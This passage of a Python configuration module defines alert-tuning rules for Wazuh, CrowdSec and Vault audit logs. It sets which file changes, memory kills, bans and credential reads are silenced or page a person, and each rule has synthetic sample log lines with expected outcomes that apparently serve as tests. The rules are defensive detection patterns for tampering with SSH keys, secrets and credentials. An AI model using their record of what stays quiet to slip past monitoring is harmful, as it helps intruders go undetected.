            neighbor(syscheck(554, "data", "/etc/systemd/system/aegis-new.service"), 101004, 7, via="syscheck",
                     note="A unit added."),
            neighbor(syscheck(550, "data", "/opt/aegisforge/docker-compose.yml", FULL_CHANGE), 101004, 7,
                     via="syscheck", note="The compose file's content changed."),
        ],
    },
    {
        "slug": "deploy-changed-any-other-file",
        "title": "Any other file a deploy writes is recorded, and the drift check holds the verdict",
        "kind": "quiet",
        "match": {"parent_rule": ["550", "553", "554"], "field": "file", "pattern": r"^/opt/aegisforge",
                  "server": "data"},
        "action": {"do": "quiet", "level": 3, "rule_id": 101005, "order": 200},
        "reason": ("Everything else a deploy writes under /opt/aegisforge (application code, scripts, seeds, "
                   "lockfiles, rsync's temporary names) is recorded at 3. The drift check hashes every deployed "
                   "file against the last deploy's manifest every five minutes and pages on a file no deploy "
                   "explains, so this rule does not have to."),
        "seen_count": None, "seen_period": "in the same 33 deploys",
        "samples": [
            ours(syscheck(550, "data", "/opt/aegisforge/app/app.py", FULL_CHANGE), rule=101005, via="syscheck",
                 note="Application code changed by a deploy."),
            ours(syscheck(554, "data", "/opt/aegisforge/alert-reader/requirements.lock"), rule=101005, via="syscheck",
                 note="A lockfile added."),
            ours(syscheck(554, "data", "/opt/aegisforge/.restore.sh.pcUNff"), rule=101005, via="syscheck",
                 note="rsync's temporary name."),
            neighbor(syscheck(554, "data", "/mnt/aegis-data/vault/secrets/worker-role-id"), 100910, 13, via="syscheck",
                     note="A file added under the secrets folder trips the ladder."),
        ],
    },
    {
        "slug": "container-killed-by-its-own-memory-cap",
        "title": "A container's own process killed by its memory cap is recorded, not paged",
        "kind": "quiet",
        "match": {"parent_rule": "5108", "server": "web",
                  "text": r"Memory cgroup out of memory: Killed process \d+ \((?:node|nginx)\)"},
        "action": {"do": "quiet", "level": 5, "rule_id": 101006},
        "reason": ("A cgroup kill of the web application's own process is the memory cap working, not a host out of "
                   "memory. A cgroup kill of any other process (a database, a security agent) and any host-wide kill "
                   "still alert at 12: a killed Falco is a gap in detection."),
        "seen_count": 10, "seen_period": "in 3 days",
        "samples": [
            ours(OOM.format(host="web", scope="Memory cgroup out of memory", proc="node"), rule=101006, level=5),
            neighbor(OOM.format(host="web", scope="Memory cgroup out of memory", proc="postgres"), 5108, 12,
                     note="Another process killed in a cgroup."),
            neighbor(OOM.format(host="web", scope="Out of memory", proc="node"), 5108, 12,
                     note="A host-wide kill."),
            neighbor(OOM.format(host="data", scope="Memory cgroup out of memory", proc="node"), 5108, 12,
                     note="The same on the data server."),
            neighbor(OOM.format(host="data", scope="Memory cgroup out of memory", proc="falco"), 5108, 12,
                     note="Falco killed: a gap in detection, still pages."),
        ],
    },
    {
        "slug": "rootcheck-on-the-container-snapshot-directory",
        "title": "Rootcheck's link-count finding on the container runtime's snapshot directory is normal",
        "kind": "quiet",
        "match": {"parent_rule": "510", "server": "web",
                  "text": (r"Files hidden inside directory "
                           r"'/var/lib/containerd/io\.containerd\.snapshotter\.v1\.overlayfs/snapshots'")},
        "action": {"do": "quiet", "level": 3, "rule_id": 101007},
        "reason": ("Rootcheck's link-count heuristic fires on the runtime's own snapshot directory, which Docker "
                   "changes with every pull. Only that directory, only on the web server."),
        "seen_count": 4, "seen_period": "at level 7",
        "samples": [
            {"kind": OURS, "line": "Files hidden inside directory '/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots'. Link count does not match number of files (217,220).",
             "expect": {"quiet": True, "level": 3, "rule": "101007", "via": "rootcheck", "agent": "web"}, "note": ""},
            {"kind": NEIGHBOR, "line": "Files hidden inside directory '/var/lib/docker/rootfs/overlayfs'. Link count does not match number of files (21,22).",
             "expect": {"rule": "510", "level": 7, "via": "rootcheck", "agent": "web"}, "note": "Another directory."},
            {"kind": NEIGHBOR, "line": "Files hidden inside directory '/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots'. Link count does not match number of files (217,220).",
             "expect": {"rule": "510", "level": 7, "via": "rootcheck", "agent": "data"},
             "note": "The same directory on the data server."},
        ],
    },
    {
        "slug": "drift-check-found-a-file-no-deploy-explains",
        "title": "A deployed file that no deploy explains tells a person",
        "kind": "level",
        "match": {"program_name": "^aegis-drift$", "match": "^DRIFT "},
        "action": {"do": "level", "level": 10, "cooldown": 3600, "rule_id": 100913, "order": 320,
                   "groups": ["syscheck", "pci_dss_11.5"]},
        "reason": ("This is what the deploy-churn rules defer to. The drift check hashes every deployed file against "
                   "the manifest the last deploy recorded; a file that changed, is new or is missing and that no "
                   "deploy explains pages, at most hourly per path while the drift lasts."),
        "seen_count": None, "seen_period": "",
        "samples": [],
    },
    {
        "slug": "detection-trace-canary",
        "title": "A detection trace: someone ran aegis trace, and this is its canary file",
        "kind": "level",
        "match": {"parent_rule": ["554"], "field": "file", "pattern": r"/aegis-trace-[A-Za-z0-9._-]+$"},
        "action": {"do": "level", "level": 10, "cooldown": 10, "rule_id": 100901, "order": 90,
                   "groups": ["syscheck", "aegis_trace"]},
        "reason": ("`aegis trace` creates one empty file named aegis-trace-<marker> in the watched folder and "
                   "follows it to a person's phone. The name is the whole test: nothing else on a server is "
                   "called that, so this rule tells a person only when somebody asked to be told."),
        "seen_count": None, "seen_period": "",
        "samples": [
            neighbor(syscheck(554, "data", "/host/etc/aegis-trace-check-1"), 100901, 10, via="syscheck",
                     note="The canary a trace leaves."),
            neighbor(syscheck(554, "data", "/host/etc/aegis-tracer.conf"), 554, 5, via="syscheck",
                     note="A file that only resembles the canary's name stays the stock rule."),
        ],
    },
    {
        "slug": "web-host-critical-files-changed",
        "title": "A change to SSH trust, a systemd unit or the local binaries on the web server tells a person",
        "kind": "level",
        "match": {"parent_rule": ["550", "553", "554"], "field": "file",
                  "pattern": r"^/etc/systemd/system|^/root/\.ssh|^/usr/local/sbin", "server": "web"},
        "action": {"do": "level", "level": 10, "cooldown": 300, "rule_id": 100920, "order": 310,
                   "groups": ["syscheck", "pci_dss_11.5"]},
        "reason": ("These paths should essentially never change outside a deploy. The web server redeploys "
                   "constantly, so it pages a person to triage but does not trip the ladder (the data server's "
                   "version of this lesson does, as a floor)."),
        "seen_count": None, "seen_period": "",
        "samples": [],
    },
    {
        "slug": "crowdsec-ban-recorded",
        "title": "Every CrowdSec ban is recorded at level 3 and never pages by itself",
        "kind": "level",
        "match": {"decoded_as": "json", "fields": {"source": "^crowdsec$", "event": "^decision$"}},
        "action": {"do": "level", "level": 3, "rule_id": 100930, "order": 300},
        "reason": ("Background scanning produces about 30 bans a DAY, every one already blocked. Each ban is a "
                   "level-3 alert in the dashboard. Only two things earn a page: a surge and an SSH attack."),
        "seen_count": 197, "seen_period": "of 264 pushes in a week were bans",
        "samples": [
            ours('{"source":"crowdsec","event":"decision","ip":"203.0.113.9","scope":"Ip","type":"ban","duration":"4h",'
                 '"scenario":"crowdsecurity/http-probing","origin":"crowdsec","machine":"security"}', rule=100930),
        ],
    },
    {
        "slug": "ban-surge-tells-a-person",
        "title": "Thirty bans in ten minutes is a campaign and tells a person once",
        "kind": "threshold",
        "match": {"parent_slug": "crowdsec-ban-recorded"},
        "action": {"do": "threshold", "count": 30, "seconds": 600, "cooldown": 1800, "level": 10,
                   "rule_id": 100931, "order": 500},
        "reason": ("Background is about 30 bans a day. Thirty in ten minutes pages once, then stays quiet for half an "
                   "hour."),
        "seen_count": None, "seen_period": "",
        "samples": [],
    },
    {
        "slug": "ssh-scenario-ban-tells-a-person",
        "title": "A ban for any SSH scenario tells a person",
        "kind": "level",
        "match": {"parent_slug": "crowdsec-ban-recorded", "fields": {"scenario": "ssh"}},
        "action": {"do": "level", "level": 10, "cooldown": 300, "rule_id": 100932, "order": 310},
        "reason": ("Public port 22 is closed on every server, so an SSH scenario firing at all means something "
                   "reached SSH that should not have."),
        "seen_count": None, "seen_period": "",
        "samples": [
            neighbor('{"source":"crowdsec","event":"decision","ip":"203.0.113.9","scope":"Ip","type":"ban","duration":"4h",'
                     '"scenario":"crowdsecurity/ssh-bf","origin":"crowdsec","machine":"security"}', 100932, 10,
                     note="An SSH scenario ban."),
            neighbor('{"source":"crowdsec","event":"decision","ip":"203.0.113.9","scope":"Ip","type":"ban","duration":"4h",'
                     '"scenario":"crowdsecurity/http-probing","origin":"crowdsec","machine":"security"}', 100930, 3,
                     note="A web scenario ban stays recorded."),
        ],
    },
    {
        "slug": "vault-audit-credential-response",
        "title": "A Vault response for an application credential or Transit key is counted",
        "kind": "level",
        "match": {"text": CRED_PATH},
        "action": {"do": "level", "level": 0, "rule_id": 100990, "order": 300, "groups": ["vault_audit"]},
        "reason": ("Vault's audit log goes to Wazuh as counts and refusals, not every read. The response entry (not "
                   "the request) is the one that counts. This rule is the parent of the next four and never alerts "
                   "on its own."),
        "seen_count": None, "seen_period": "",
        "samples": [],
    },
    {
        "slug": "vault-audit-permission-denied",
        "title": "Vault refusing a read of a credential tells a person",
        "kind": "level",
        "match": {"parent_slug": "vault-audit-credential-response", "text": r'"error":"[^"]*permission denied'},
        "action": {"do": "level", "level": 10, "cooldown": 300, "rule_id": 100991, "order": 310,
                   "groups": ["vault_audit"]},
        "reason": "Any refusal on a credential: Vault's response entry carries a top-level error. Judged before the next rule.",
        "seen_count": None, "seen_period": "",
        "samples": [
            neighbor(vault_line(["default"], "secret/data/app/12/credentials/34", error="1 error occurred: permission denied"),
                     100991, 10, note="A read denied to a role with no grant."),
        ],
    },
    {
        "slug": "vault-audit-policy-outside-the-allowed-list",
        "title": "A credential read by a token with a policy outside the allowed list tells a person",
        "kind": "level",
        "match": {"parent_slug": "vault-audit-credential-response",
                  "text": (r'"policies":\[(?:"(?:' + ALLOWED_POLICIES + r')",)*"(?!(?:' + ALLOWED_POLICIES +
                           r')")[^"]*"')},
        "action": {"do": "level", "level": 10, "cooldown": 300, "rule_id": 100992, "order": 320,
                   "groups": ["vault_audit"]},
        "reason": ("The allowed roles are the worker, the housekeeping role and the application. A read by a token "
                   "with ANY policy outside that list (a person's admin token, the root token) is not a running "
                   "job's. After the allowed elements are consumed, the next policy name must not be an allowed one."),
        "seen_count": None, "seen_period": "",
        "samples": [
            neighbor(vault_line(["admin-human", "default"], "secret/data/app/12/credentials/34"), 100992, 10,
                     note="A person's admin token."),
            neighbor(vault_line(["worker-policy", "root"], "secret/data/app/12/credentials/34"), 100992, 10,
                     note="The worker policy plus one more."),
        ],
    },
    {
        "slug": "vault-audit-worker-read-counted",
        "title": "A credential read by the worker role is counted and never pages",
        "kind": "level",
        "match": {"parent_slug": "vault-audit-credential-response", "text": r'"policies":\[[^\]]*"worker-policy"'},
        "action": {"do": "level", "level": 3, "rule_id": 100993, "order": 330, "groups": ["vault_audit"]},
        "reason": "Every normal read is recorded and counted so a role that reads far more than the job volume is visible.",
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(vault_line(["worker-policy", "default"], "secret/data/app/12/credentials/34"), rule=100993),
            ours(vault_line(["worker-policy", "default"], "secret/metadata/app/12/credentials/", operation="list"),
                 rule=100993),
        ],
    },
    {
        "slug": "vault-audit-other-allowed-role-counted",
        "title": "A credential read by the housekeeping or application role is counted apart",
        "kind": "level",
        "match": {"parent_slug": "vault-audit-credential-response",
                  "text": r'"policies":\[[^\]]*"(?:housekeeping-policy|app-policy)"'},
        "action": {"do": "level", "level": 3, "rule_id": 100994, "order": 340, "groups": ["vault_audit"]},
        "reason": "The other allowed roles are counted apart so a role that should read rarely is visible.",
        "seen_count": None, "seen_period": "",
        "samples": [
            ours(vault_line(["housekeeping-policy", "default"], "transit/decrypt/app-12", operation="update",
                            mount="transit"), rule=100994),
            ours(vault_line(["app-policy", "default"], "transit/decrypt/app-12", operation="update", mount="transit"),
                 rule=100994),
        ],
    },
    # ---- the floors -------------------------------------------------------------------------
    {
        "slug": "floor-ssh-keys-or-secrets-changed",
        "title": "A file change in the SSH keys folder or the secrets folder on the data server trips the ladder",
        "kind": "level",
        "match": {"parent_rule": ["550", "553", "554"], "field": "file",
                  "pattern": r"^/root/\.ssh|^/mnt/aegis-data/vault/secrets", "server": "data"},
        "action": {"do": "level", "level": 13, "cooldown": 60, "rule_id": 100910, "ladder": True,
                   "groups": ["syscheck", "pci_dss_11.5"]},
        "reason": ("These paths are written by nothing a deploy does. The first version also armed on the deploy "
                   "paths and locked production down on its own deploy three minutes after arming; those paths are "
                   "page-class now and this one is reserved for SSH trust and the seal material. A floor: it cannot "
                   "be switched off, and no other lesson may quiet what it guards."),
        "seen_count": None, "seen_period": "",
        "floor": True,
        "samples": [],
    },
    {
        "slug": "floor-ssh-burst-from-inside-the-network",
        "title": "A burst of failed SSH logins from inside the private network trips the ladder",
        "kind": "level",
        "match": {"parent_rule": "5712", "server": "data"},
        "action": {"do": "level", "level": 13, "cooldown": 60, "rule_id": 100911, "ladder": True},
        "reason": ("Public port 22 is closed, so only private-network and administration-path sources exist. A "
                   "password-guessing pattern from inside means assume the web server is hostile. A floor: it "
                   "cannot be switched off."),
        "seen_count": None, "seen_period": "",
        "floor": True,
        "samples": [],
    },
]

LESSONS = {"falco": FALCO, "crowdsec": CROWDSEC, "wazuh": WAZUH}
